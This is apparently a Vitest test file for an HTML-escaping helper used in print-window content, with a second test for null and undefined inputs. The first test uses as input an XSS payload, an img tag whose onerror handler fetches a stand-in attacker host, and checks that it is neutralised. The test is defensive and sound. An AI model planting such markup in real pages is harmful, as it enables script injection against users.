import { describe, expect, it } from 'vitest';
import { escapeHtml } from '../utils/html';

describe('escapeHtml (N-38)', () => {
  it('neutralises markup in print-window content', () => {
    const payload = `<img src=x onerror="fetch('//attacker.example')">'&`;
    const out = escapeHtml(payload);
    expect(out).not.toMatch(/[<>"']/);
    expect(out).toBe('&lt;img src=x onerror=&quot;fetch(&#39;//attacker.example&#39;)&quot;&gt;&#39;&amp;');
  });

  it('renders null and undefined as empty text', () => {
    expect(escapeHtml(null)).toBe('');
    expect(escapeHtml(undefined)).toBe('');
  });
});
